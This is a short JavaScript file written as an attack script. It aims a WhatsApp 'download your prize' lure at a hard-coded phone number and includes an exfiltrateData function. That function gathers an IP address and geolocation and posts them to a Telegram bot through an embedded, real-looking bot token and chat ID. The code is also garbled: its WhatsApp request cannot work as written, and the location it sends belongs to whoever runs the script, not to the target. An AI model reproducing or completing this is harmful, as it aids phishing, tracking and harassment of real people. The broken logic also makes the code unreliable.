const targetNumber = '+62881023471028'; // Replace with target's number
const telegramBotToken = '8376927632:AAEY43fKERirYSEQJyT1fBsgvUcHwYFlvkY'; // Replace with your Telegram bot token
const telegramChatId = '8203675037'; // Replace with your Telegram chat ID

async function sendWhatsAppMessage() {
    const message = `
    <div>
        <a href="https://xnxx.com" download>Click here to download your prize!</a>
    </div>
    `;

    const response = await fetch(`https://web.whatsapp.com/send?phone=${targetNumber}`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/x-www-form-urlencoded',
        },
        body: new URLSearchParams({
            body: message,
        }),
    });

    if (response.ok) {
        console.log('Message sent successfully');
    } else {
        console.error('Failed to send message');
    }
}

async function exfiltrateData() {
    const ipResponse = await fetch('https://api.ipify.org?format=json');
    const ipData = await ipResponse.json();
    const ipAddress = ipData.ip;

    const locationResponse = await fetch(`https://ipapi.co/${ipAddress}/json/`);
    const locationData = await locationResponse.json();
    const location = `${locationData.city}, ${locationData.region}, ${locationData.country_name}`;

    const data = `IP Address: ${ipAddress}\nLocation: ${location}`;

    await fetch(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            chat_id: telegramChatId,
            text: data,
        }),
    });
}

sendWhatsAppMessage();
exfiltrateData();